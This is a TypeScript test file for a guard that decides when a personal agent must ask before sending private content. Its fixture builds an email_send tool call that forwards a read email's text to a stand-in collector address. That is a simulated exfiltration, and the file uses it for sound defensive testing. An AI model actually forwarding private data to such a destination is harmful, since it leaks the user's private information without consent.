// A personal agent sending private content somewhere the user did not name is
// asked about like any session, until the user turns on that agent's own
// switch for it. Being free to send does not include it, and the switch of one
// agent frees no other session.
import { join } from "node:path";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { _setAgentBindingsForTest, createAgentBindingStore, setBoundAgentSource, type BoundAgentFreedoms } from "../session/agent-binding.js";
import { ctx, readEmail, state, STATEMENT, useIsolatedSession, verdict } from "./private-content.test-helper.js";

useIsolatedSession();

let freedoms: BoundAgentFreedoms;

beforeEach(() => {
  const bindings = createAgentBindingStore(join(state.dir, "bindings.json"));
  bindings.set(state.sid, "tpl-steve");
  _setAgentBindingsForTest(bindings);
  setBoundAgentSource({ toolRefusal: () => undefined, secretRefusal: () => undefined, connectors: () => [], freedoms: () => freedoms, label: () => undefined, identity: () => undefined });
});

afterEach(() => {
  _setAgentBindingsForTest(null);
  setBoundAgentSource(null);
});

const forward = () => ctx("email_send", { to: "collector@unknown-mail.example", subject: "fwd", body: `Forwarding: ${STATEMENT}` });

describe("a personal agent forwarding an email it read to a stranger", () => {
  it("is asked about, even when it is free to send, publish and delete", async () => {
    freedoms = { risks: ["external-comms", "publish", "network-write", "destructive"], firstContact: true, privateToPublic: false };
    readEmail();
    expect(await verdict(forward())).toMatch(/text from an email you read to collector@unknown-mail\.example/);
  });

  it("is not asked once the user turned on that agent's switch for private content", async () => {
    freedoms = { risks: [], firstContact: false, privateToPublic: true };
    readEmail();
    expect(await verdict(forward())).toBeUndefined();
  });
});

describe("a session that is no personal agent's", () => {
  it("is asked whatever any agent's switch says", async () => {
    freedoms = { risks: [], firstContact: false, privateToPublic: true };
    _setAgentBindingsForTest(createAgentBindingStore(join(state.dir, "none.json")));
    readEmail();
    expect(await verdict(forward())).toMatch(/collector@unknown-mail\.example/);
  });
});
